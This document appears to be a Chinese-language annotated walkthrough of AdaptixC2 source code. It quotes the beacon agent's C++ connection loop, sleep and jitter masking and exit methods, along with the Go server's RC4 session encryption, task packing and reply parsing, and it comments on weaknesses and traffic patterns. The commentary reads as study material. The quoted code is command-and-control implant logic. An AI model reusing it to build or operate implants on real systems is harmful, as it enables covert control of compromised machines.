			g_Agent->proxyfire->ProcessTunnels(packerOut);
			g_Agent->pivotter->ProcessPivots(packerOut);
			g_AsyncBofManager->ProcessAsyncBofs(packerOut);

			if (g_Agent->IsActive()) {
				const BOOL hasOutput = (packerOut->datasize() >= 8);
				g_Connector->Sleep(g_AsyncBofManager->GetWakeupEvent(), g_Agent->GetWorkingSleep(), g_Agent->config->sleep_delay, g_Agent->config->jitter_delay, hasOutput);
			}

		} while (g_Connector->IsConnected() && g_Agent->IsActive());

		if (!g_Agent->IsActive() && g_Connector->IsConnected()) {
			g_Agent->commander->Exit(packerOut);
			packerOut->Set32(0, packerOut->datasize());
			g_Connector->Exchange(packerOut->data(), packerOut->datasize(), g_Agent->SessionKey);
			g_Connector->RecvClear();
		}

		g_Connector->Disconnect();

	} while (g_Agent->IsActive());

	packerOut->Clear(FALSE);
	delete packerOut;

	g_Connector->CloseConnector();
	AgentExit(g_Agent->config->exit_method);
	return 0;
}

void AgentExit(const int method)
{
	if (method == 1)
		ApiNt->RtlExitUserThread(STATUS_SUCCESS);
	else if (method == 2)
		ApiNt->RtlExitUserProcess(STATUS_SUCCESS);
}
```

补写注释：

启动顺序：`ApiLoad()` 解析动态 API → `new Agent()`（内部 `AgentConfig` 解内嵌 profile 并生成 `SessionKey`）→ `CreateConnector()`（按 `BEACON_HTTP`/`SMB`/`TCP`/`DNS` 宏四选一，本插件构建时由 `-D` 宏决定）→ 初始化异步 BOF 管理器 `Boffer` → `BuildBeat` + `SetProfile` → `packerOut` 预置 4 字节 0。

内层循环（62–88）：有输出（`datasize() > 4`）时 `Set32` 回填总长并 `Exchange` 发送，随后 `Clear(TRUE)` 重新占位；无输出时发 `Exchange(nullptr, 0, SessionKey)`（空 body + 心跳头）。随后 `RecvSize() > 0` 才交给 `commander->ProcessCommandTasks`（未归档文件 `src_beacon/beacon/Commander.cpp` 第 23 行起），再依次调用 `ProcessDownloader`、`ProcessJobs`、`ProcessTunnels`、`ProcessPivots`、`ProcessAsyncBofs` 把文件下载、任务输出、隧道数据等追加进 `packerOut`。

第 83–86 行：只有 `IsActive()` 为真（未过 `kill_date`）才进入睡眠判断，且把 `hasOutput = (packerOut->datasize() >= 8)` 传给 `Sleep`——`>= 8` 表示至少有 4 字节总长 + 4 字节一条最小记录头。内层 `do...while (IsConnected() && IsActive())` 断开后回到外层 `do` 的 `WaitForConnection()` 尝试重连。

退出分支（90–95）：`IsActive()` 为假但连接还在时，调用 `commander->Exit(packerOut)` 追加退出记录，回填总长并最后一次 `Exchange` 告知服务端，然后 `Disconnect`，外层条件也不成立而退出。最后释放 `packerOut`、`CloseConnector()`，按 `exit_method` 调 `AgentExit`：`1` 为 `RtlExitUserThread`（只退出当前线程，适合注入/劫持场景保留宿主进程），`2` 为 `RtlExitUserProcess`（直接结束整个宿主进程）。

### Connector::Sleep 基类默认实现：hasOutput 时完全跳过睡眠（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Connector.h` 第 5–31 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/Connector.h)）：

```cpp
class Connector
{
public:
	virtual BOOL SetProfile(void* profile, BYTE* beat, ULONG beatSize) = 0;

	virtual BOOL WaitForConnection() { return TRUE; }

	virtual BOOL IsConnected() { return TRUE; }

	virtual void Disconnect() {}

	virtual void Exchange(BYTE* plainData, ULONG plainSize, BYTE* sessionKey) = 0;

	virtual BYTE* RecvData() = 0;
	virtual int   RecvSize() = 0;
	virtual void  RecvClear() = 0;

	virtual void Sleep(HANDLE wakeupEvent, ULONG workingSleep, ULONG sleepDelay, ULONG jitter, BOOL hasOutput)
	{
		if (!hasOutput)
			WaitMaskWithEvent(wakeupEvent, workingSleep, sleepDelay, jitter);
	}

	virtual void CloseConnector() = 0;

	virtual ~Connector() {}
};
```

补写注释：

基类 `Connector` 定义了监听器无关的虚接口，`Sleep`（22–26 行）默认实现只有一行有效逻辑：`if (!hasOutput) WaitMaskWithEvent(...)`。**只要本轮有任务输出待回传，就完全不睡眠**，立刻进入下一轮 `Exchange` 把数据推回服务端，直到某轮没有新输出才恢复 sleep/jitter 节奏。这在流量侧表现为明显的“空闲期低频心跳、出结果后瞬时密集连发”节奏突变。

### WaitMaskWithEvent：PR #379 单向向下抖动与事件唤醒（`AdaptixServer/extenders/beacon_agent/src_beacon/beacon/WaitMask.cpp` 第 3–49 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/src_beacon/beacon/WaitMask.cpp)）：

```cpp
void WaitMask(ULONG worktime, ULONG sleepTime, ULONG jitter) 
{
    ULONG maxSleepTime = 0;
    if (worktime) {
        maxSleepTime = worktime * 1000;
    }
    else if (sleepTime) {
        maxSleepTime = sleepTime * 1000;
        if (jitter) {
            ULONG deltaTime = 0;
            ULONG minTime = sleepTime * jitter / 100;
            if (minTime)
                deltaTime = GenerateRandom32() % minTime;
            if (deltaTime < maxSleepTime)
                maxSleepTime -= deltaTime * 1000; // deltaTime is seconds, maxSleepTime is milliseconds
        }
    }
    mySleep(maxSleepTime);
}

void WaitMaskWithEvent(HANDLE hEvent, ULONG worktime, ULONG sleepTime, ULONG jitter)
{
    ULONG maxSleepTime = 0;
    if (worktime) {
        maxSleepTime = worktime * 1000;
    }
    else if (sleepTime) {
        maxSleepTime = sleepTime * 1000;
        if (jitter) {
            ULONG deltaTime = 0;
            ULONG minTime = sleepTime * jitter / 100;
            if (minTime)
                deltaTime = GenerateRandom32() % minTime;
            if (deltaTime < maxSleepTime)
                maxSleepTime -= deltaTime * 1000; // deltaTime is seconds, maxSleepTime is milliseconds
        }
    }
    
    if (hEvent) {
        DWORD waitResult = ApiWin->WaitForSingleObject(hEvent, maxSleepTime);
        if (waitResult == WAIT_OBJECT_0)
            ApiWin->ResetEvent(hEvent);
    }
    else {
        ApiWin->Sleep(maxSleepTime);
    }
}
```

补写注释：

当前提交正是合并 PR #379（`fix-beacon-jitter-units`）的结果：`maxSleepTime` 以毫秒计（`sleepTime * 1000`），`minTime = sleepTime * jitter / 100`（单位是**秒**），`deltaTime = GenerateRandom32() % minTime` 得到 `[0, minTime)` 秒，然后 `maxSleepTime -= deltaTime * 1000`。

与常见双向对称抖动（`sleep ± jitter`）不同，这里是**单向向下减**：实际睡眠区间是 `(sleep - floor((sleep*jitter/100 - 1)*1000), sleep]` 毫秒，恒小于等于配置的 `sleepTime`，长期均值低于 `sleep`。而且第 36 行 `if (deltaTime < maxSleepTime)` 仍把“秒”与“毫秒”直接比较（注释 17/37 行自己也承认了单位不同）：正常 `jitter` 下 `minTime <= sleepTime` 所以基本恒真；只有当 `jitter >= 100` 且随机出的秒数超过毫秒数值时才不会减（正常 UI 百分比配置下碰不到，但属于残留比较口径不一致）。若配置了 `worktime`（由 `Agent::GetWorkingSleep` 算出的距下一工作窗口秒数），则直接用 `worktime * 1000` 长睡、不叠加抖动。

传入 `hEvent`（异步 BOF 唤醒事件）时用 `WaitForSingleObject(hEvent, maxSleepTime)`，收到 `WAIT_OBJECT_0` 立即 `ResetEvent` 返回（提前醒来发结果）；`hEvent` 为空退化为 `ApiWin->Sleep`。`WaitMask`（3–21 行）是不带事件句柄的同逻辑包装。


## 4. Go 插件侧加密封装、任务打包与回包解析

### 服务端会话加密对称层：ProcessData 先 Decrypt，PackData 后 Encrypt（`AdaptixServer/core/server/utils.go` 第 107–123 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/core/server/utils.go)）：

```go
func (a *Agent) ProcessData(packedData []byte) error {
	data := a.GetData()
	decrypted, err := a.Extender.Decrypt(packedData, data.SessionKey)
	if err != nil {
		return err
	}
	return a.Extender.ProcessData(data, decrypted)
}

func (a *Agent) PackData(tasks []adaptix.TaskData) ([]byte, error) {
	data := a.GetData()
	packed, err := a.Extender.PackTasks(data, tasks)
	if err != nil {
		return nil, err
	}
	return a.Extender.Encrypt(packed, data.SessionKey)
}
```

补写注释：

服务端核心 `Agent.ProcessData`（107–114）先用插件 `Decrypt(packedData, data.SessionKey)` 解密，再调插件的 `Extender.ProcessData(data, decrypted)` 解析明文；`Agent.PackData`（116–123）先调插件 `PackTasks` 打包出明文，再用 `Extender.Encrypt(..., data.SessionKey)` 加密。因此插件里 `pl_main.go` 的 `ProcessData`/`PackTasks` 拿到的都是**已解密的明文 / 待加密的明文**，与 C++ 侧 `Exchange` 里的 `EncryptRC4`/`DecryptRC4` 正好对称。

### Encrypt/Decrypt/PackTasks：SessionKey RC4 与 taskId 尾部追加（`AdaptixServer/extenders/beacon_agent/pl_main.go` 第 807–851 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go)）：

```go
func (ext *ExtenderAgent) Encrypt(data []byte, key []byte) ([]byte, error) {
	/// START CODE
	return RC4Crypt(data, key)
	/// END CODE
}

func (ext *ExtenderAgent) Decrypt(data []byte, key []byte) ([]byte, error) {
	/// START CODE
	return RC4Crypt(data, key)
	/// END CODE
}

func (ext *ExtenderAgent) PackTasks(agentData adaptix.AgentData, tasks []adaptix.TaskData) ([]byte, error) {

	var packData []byte

	/// START CODE HERE

	var (
		array []interface{}
		err   error
	)

	for _, taskData := range tasks {
		taskId, err := strconv.ParseInt(taskData.TaskId, 16, 64)
		if err != nil {
			return nil, err
		}
		array = append(array, taskData.Data)
		array = append(array, int(taskId))
	}

	packData, err = PackArray(array)
	if err != nil {
		return nil, err
	}

	size := make([]byte, 4)
	binary.LittleEndian.PutUint32(size, uint32(len(packData)))
	packData = append(size, packData...)

	/// END CODE

	return packData, nil
}
```

补写注释：

`Encrypt` 与 `Decrypt`（807–817）都直接转调 `RC4Crypt(data, key)`。`PackTasks`（819–851）遍历 `tasks`：把 `taskData.TaskId` 从 16 进制字符串解析成整数，然后 `array = append(array, taskData.Data)`（注意类型是 `[]byte`），再 `array = append(array, int(taskId))`。

结合 `pl_packer.go` 的 `PackArray` 规则（已在本专题第 2 篇逐段注释）：`[]byte` 元素**原样平铺、不写长度前缀**，`int` 元素写 4 字节**小端**。而 `CreateCommand` 生成的 `taskData.Data` 本身开头就是 `PackArray([COMMAND_X, 参数...])` 的小端字节流，因此拼出来的下行字节流布局为：

`[uint32 LE 总长][COMMAND_X LE4][参数1]...[taskId LE4][COMMAND_X LE4][参数2]...[taskId LE4]...`

即 **taskId 排在每条任务参数的最后面**，紧跟其后就是下一条的 `COMMAND_X`（或整段结束）。客户端未归档的 `src_beacon/beacon/Commander.cpp` 第 23–40 行先 `Unpack32()` 读小端 `packerSize`、校验 `packerSize > recvSize - 4` 后返回，然后 `while (inPacker->datasize() < packerSize + 4)` 循环 `CommandId = inPacker->Unpack32()`（小端）并 switch 分发；各 `CmdXxx`（例如 `CmdCat`，同文件 156–179 行）先把命令参数读完后才 `taskId = inPacker->Unpack32()`，与这里 taskId 在尾部的布局严格吻合。

### CreateCommand 尾部：upload 存服务端内存与 PackArray 序列化（`AdaptixServer/extenders/beacon_agent/pl_main.go` 第 1489–1522 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go)）：

```go
	case "upload":
		var fileName string
		var localFile string
		var fileContent []byte

		fileName, err = getStringArg(args, "remote_path")
		if err != nil {
			goto RET
		}
		localFile, err = getStringArg(args, "local_file")
		if err != nil {
			goto RET
		}
		fileContent, err = base64.StdEncoding.DecodeString(localFile)
		if err != nil {
			goto RET
		}

		memoryId := CreateTaskCommandSaveMemory(Ts, agentData.Id, fileContent)

		array = []interface{}{COMMAND_UPLOAD, memoryId, Ts.TsConvertUTF8toCp(fileName, agentData.ACP)}

	default:
		err = errors.New(fmt.Sprintf("Command '%v' not found", command))
		goto RET
	}

	taskData.Data, err = PackArray(array)

	/// END CODE

RET:
	return taskData, messageData, err
}
```

补写注释：

`upload` 分支（1489–1510）从 `args` 取 `remote_path` 和 `local_file`（后者由 AxScript 的 `addArgFile("local_file", true)` 触发沙箱读文件并转 Base64 后填入），Base64 解码出文件字节后调 `CreateTaskCommandSaveMemory(Ts, agentData.Id, fileContent)` 把文件内容暂存在**服务端内存**里，只把返回的 `memoryId`（整数句柄）和 `COMMAND_UPLOAD` 及转换为目标机代码页的 `remote_path` 放进 `array`——所以下发任务包里不含整个文件，文件内容后续由下载器任务机制按需拉取。

未知命令走 `default` 设置 `err` 并 `goto RET`；成功路径在 1516 行 `taskData.Data, err = PackArray(array)` 序列化为小端字节数组。`CreateCommand` 中字符串路径参数普遍经 `Ts.TsConvertUTF8toCp(path, agentData.ACP)` 转成目标主机 ANSI 代码页，与回包 `ProcessData` 中的 `TsConvertCpToUTF8` 互逆。

### ProcessData 前段：decompressZlibData 容错回退与大端总长校验（`AdaptixServer/extenders/beacon_agent/pl_main.go` 第 1524–1579 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go)）：

```go
func (ext *ExtenderAgent) ProcessData(agentData adaptix.AgentData, decryptedData []byte) error {
	var outTasks []adaptix.TaskData

	taskData := adaptix.TaskData{
		Type:        adaptix.TASK_TYPE_TASK,
		AgentId:     agentData.Id,
		FinishDate:  time.Now().Unix(),
		MessageType: adaptix.MESSAGE_SUCCESS,
		Completed:   true,
		Sync:        true,
	}

	/// START CODE

	decompressed, _ := decompressZlibData(decryptedData)

	packer := CreatePacker(decompressed)

	if false == packer.CheckPacker([]string{"int"}) {
		return errors.New("failed to unmarshal message")
	}

	size := packer.ParseInt32()
	if size-4 != packer.Size() {
		return errors.New("failed to unmarshal message")
	}

	bof_output := make(map[string]bool)

	for packer.Size() >= 8 {

		if false == packer.CheckPacker([]string{"int", "int"}) {
			goto HANDLER
		}

		TaskId := packer.ParseInt32()
		commandId := packer.ParseInt32()
		task := taskData
		task.TaskId = fmt.Sprintf("%08x", TaskId)

		switch commandId {

		case COMMAND_CAT:
			if false == packer.CheckPacker([]string{"array", "array"}) {
				goto HANDLER
			}
			path := Ts.TsConvertCpToUTF8(packer.ParseString(), agentData.ACP)
			fileContent := packer.ParseBytes()
			task.Message = fmt.Sprintf("'%v' file content:", path)
			task.ClearText = string(fileContent)

		case COMMAND_CD:
			if false == packer.CheckPacker([]string{"array"}) {
				goto HANDLER
			}
			path := Ts.TsConvertCpToUTF8(packer.ParseString(), agentData.ACP)
```

补写注释：

回包入口（1538–1549）先调 `decompressZlibData(decryptedData)`，**故意用 `_` 忽略第二个返回值 `bool`**。下一节会结合 `pl_utils.go` 源码说明原因：该函数是面向 DNS 5 字节自定义帧头的“能解就解/剥头，不匹配或解压失败就原样返回 `data`”函数。普通 HTTP 回包开头是大端 4 字节总长，几乎从不满足 5 字节 DNS 帧的 `origLen == len(data)-5` 条件，于是原样返回完整 `data`。

随后 `CreatePacker(decompressed)` 建立**大端**解析器：`CheckPacker([]string{"int"})` 预检至少 4 字节 → `size = ParseInt32()` 大端读总长 → 要求 `size - 4 == packer.Size()`（即声明长度减头长必须恰好等于剩余未读字节数，否则直接 `return errors.New(...)`）。注意这个硬性 return 会被服务端 `processRequest` 的 `_ = Ts.TsAgentProcessData(...)` 吞掉，HTTP 层照样返回 200。

主循环 `for packer.Size() >= 8`（1553 行起）每次先 `CheckPacker({"int","int"})` 预检 8 字节（不足则 `goto HANDLER` 保住已解析的前序任务），然后 `TaskId := ParseInt32()`、`commandId := ParseInt32()`（**先 taskId 后 commandId，均大端**）——正好对应 C++ 回包 `outPacker->Pack32(taskId)`、`outPacker->Pack32(commandId)`。随后 switch 按 `commandId` 用 `CheckPacker` 校验参数类型并解析，例如 `COMMAND_CAT` 读两个 `array`（路径字节串与文件内容字节串），路径经 `TsConvertCpToUTF8` 转回 UTF-8。

### ProcessData 尾部：COMMAND_ERROR、default continue 与 HANDLER 部分提交（`AdaptixServer/extenders/beacon_agent/pl_main.go` 第 2468–2492 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_main.go)）：

```go
		case COMMAND_ERROR:
			if false == packer.CheckPacker([]string{"int"}) {
				goto HANDLER
			}
			errorCode := packer.ParseInt32()
			task.Message = fmt.Sprintf("Error [%d]: %s", errorCode, Ts.TsWin32Error(errorCode))
			task.MessageType = adaptix.MESSAGE_ERROR

		default:
			continue
		}

		outTasks = append(outTasks, task)
	}

HANDLER:

	/// END CODE

	for _, task := range outTasks {
		Ts.TsTaskUpdate(agentData.Id, task)
	}

	return nil
}
```

补写注释：

`COMMAND_ERROR`（2468–2475）读一个大端 int 错误码，格式化为 `Error [code]: <Win32错误描述>`（`TsWin32Error`）并把 `MessageType` 改为 `MESSAGE_ERROR`。`default: continue`（2476–2477）对未识别的 `commandId` 直接 `continue`——注意此时只消费了 8 字节的 `TaskId` 与 `commandId`，参数载荷并未按未知结构跳过，后续字节会被当成下一组 `TaskId/commandId` 继续读，属于协议向前兼容上的弱处。

`HANDLER:` 标签在 2483 行：无论是正常循环结束还是中途 `goto HANDLER`（某条记录参数 `CheckPacker` 失败或解析出错跳转过来），都会走到 2487–2489 行把**已经成功解析并 append 到 `outTasks` 的前序任务**逐条 `Ts.TsTaskUpdate(agentData.Id, task)` 提交，最后返回 `nil`。这解释了为什么 `processRequest` 可以安全地忽略 `TsAgentProcessData` 的返回错误：即使整包尾部损坏，已解析的部分任务也不会丢。

### RC4Crypt、时长解析与工作窗口位域编码（`AdaptixServer/extenders/beacon_agent/pl_utils.go` 第 207–273 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_utils.go)）：

```go
func RC4Crypt(data []byte, key []byte) ([]byte, error) {
	rc4crypt, errcrypt := rc4.NewCipher(key)
	if errcrypt != nil {
		return nil, errors.New("rc4 crypt error")
	}
	decryptData := make([]byte, len(data))
	rc4crypt.XORKeyStream(decryptData, data)
	return decryptData, nil
}

func parseDurationToSeconds(input string) (int, error) {
	re := regexp.MustCompile(`(\d+)(h|m|s)`)
	matches := re.FindAllStringSubmatch(input, -1)

	totalSeconds := 0
	for _, match := range matches {
		value, err := strconv.Atoi(match[1])
		if err != nil {
			return 0, err
		}

		switch match[2] {
		case "h":
			totalSeconds += value * 3600
		case "m":
			totalSeconds += value * 60
		case "s":
			totalSeconds += value
		}
	}

	return totalSeconds, nil
}

func parseStringToWorkingTime(WorkingTime string) (int, error) {
	IntWorkingTime := 0
	if WorkingTime != "" {
		match, err := regexp.MatchString("^[012]?[0-9]:[0-6][0-9]-[012]?[0-9]:[0-6][0-9]$", WorkingTime)
		if err != nil || match == false {
			return IntWorkingTime, errors.New("Failed to parse working time: Invalid format")
		}

		startAndEnd := strings.Split(WorkingTime, "-")
		startHourandMinutes := strings.Split(startAndEnd[0], ":")
		endHourandMinutes := strings.Split(startAndEnd[1], ":")

		startHour, _ := strconv.Atoi(startHourandMinutes[0])
		startMin, _ := strconv.Atoi(startHourandMinutes[1])
		endHour, _ := strconv.Atoi(endHourandMinutes[0])
		endMin, _ := strconv.Atoi(endHourandMinutes[1])

		if startHour < 0 || startHour > 24 || endHour < 0 || endHour > 24 || startMin < 0 || startMin > 60 || endMin < 0 || endMin > 60 {
			return IntWorkingTime, errors.New("Failed to parse working time: Incorrectly defined time")
		}

		if endHour < startHour || (startHour == endHour && endMin <= startMin) {
			return IntWorkingTime, errors.New("Failed to parse working time: The end hour cannot be earlier than the start hour")
		}

		IntWorkingTime |= startHour << 24
		IntWorkingTime |= startMin << 16
		IntWorkingTime |= endHour << 8
		IntWorkingTime |= endMin << 0
	}

	return IntWorkingTime, nil
}
```

补写注释：

`RC4Crypt`（207–215）每次新建一个 `rc4.Cipher` 对输入 `XORKeyStream` 到独立输出切片：无 IV、无 nonce、无 MAC，相同密钥重复加密相同明文会产生相同密文（纯静态流密码特性），且心跳与 body 各自每次从零状态重新开始流。

`parseDurationToSeconds`（217–239）用正则 `(\d+)(h|m|s)` 找出字符串里所有 `<数字><单位>` 片段累加成秒数——非匹配字符被静默忽略，因此像 `10s junk 5m` 会算成 310 秒，而完全不含匹配片段的乱码会静默返回 `0` 秒（无错误），导致配置里写错的 sleep 可能悄悄变成 0。

`parseStringToWorkingTime`（241–273）把 `HH:MM-HH:MM` 打包成 32 位整数：`startHour<<24 | startMin<<16 | endHour<<8 | endMin`（对应 C++ `Agent.cpp` 里 `(wt>>24)%64`、`(wt>>16)%64` 等拆位逻辑，范围 %64 正好容纳 0–63）。三个边界细节：正则允许 `[012]?[0-9]` 和 `[0-6][0-9]`，后续判断又写 `> 24` 和 `> 60`（而非 `>=`），因此 `24:60-24:60` 之类字面能过正则和范围检查（虽然 `24:60` 这种值后续 `endMin <= startMin` 等比较仍可能拦下部分组合，但 `:60` 分钟本身在单段合法比较下不被拒绝）；最关键的是第 262–264 行**明确拒绝 `endHour < startHour`**，所以跨午夜窗口（如 `22:00-06:00`）在配置生成端就会报错，只有 C++ 侧位运算本身看似能表示跨午夜。

### decompressZlibData：5 字节自定义帧头与失败原样回退（`AdaptixServer/extenders/beacon_agent/pl_utils.go` 第 363–394 行）

原文（[库内归档文件](../上游原文/AdaptixC2/AdaptixServer/extenders/beacon_agent/pl_utils.go)）：

```go
func decompressZlibData(data []byte) ([]byte, bool) {
	if len(data) < dnsFrameHeaderSize {
		return data, false
	}
	flags := data[0]
	origLen := int(data[1]) | int(data[2])<<8 | int(data[3])<<16 | int(data[4])<<24

	if origLen <= 0 {
		return data, false
	}

	payload := data[dnsFrameHeaderSize:]
	if (flags & dnsCompressFlag) != 0 {
		r, err := zlib.NewReader(bytes.NewReader(payload))
		if err != nil {
			return data, false
		}
		var buf bytes.Buffer
		_, err = io.Copy(&buf, r)
		_ = r.Close()
		if err == nil && buf.Len() == origLen {
			return buf.Bytes(), true
		}
		return data, false
	}

	if len(payload) == origLen {
		return payload, true
	}

	return data, false
}
```

补写注释：

帧头常量定义在同文件第 109–110 行：`dnsFrameHeaderSize = 5 // flags:1 + origLen:4`、`dnsCompressFlag = 0x1`。解析规则：不足 5 字节 → `return data, false`；`origLen` 由 `data[1..4]` 按**小端**拼出（`data[1] | data[2]<<8 | data[3]<<16 | data[4]<<24`）；`origLen <= 0` → `return data, false`；`payload = data[5:]`。若 `flags & 0x1 != 0` 则 zlib 解压并要求解压后长度恰好等于 `origLen` 才返回 `(buf.Bytes(), true)`；未压缩分支要求 `len(payload) == origLen` 返回 `(payload, true)`（剥掉 5 字节头）；其余任何不匹配一律 `return data, false`。

全仓 C++ 侧只有 `ConnectorDNS.cpp`（`minCompressSize = 512` 阈值与 `DnsCodec::Compress`）配合 `DnsCodec.cpp`（内嵌 miniz `compress2`）构造这种带 5 字节头的压缩帧，而该帧的解包就在服务端 `ProcessData` 入口复用了 `decompressZlibData`（插件多协议共用 `pl_main.go`/`pl_utils.go`）。对 HTTP 回包而言：第 1 字节是大端总长的最高字节（回包 <16 MiB 时通常为 0，即未压缩分支），`origLen` 是第 2–5 字节拼出的值，只有巧合等于 `len(data)-5` 时才会误剥前 5 字节（概率极低但静态上并非数学上绝对为零）；正常情况下返回原 `data`、`false`，由第 1542–1549 行 `CheckPacker` 与大端 `size-4` 精确校验兜底——这就是第 1538 行必须用 `_` 忽略 bool 的原因。
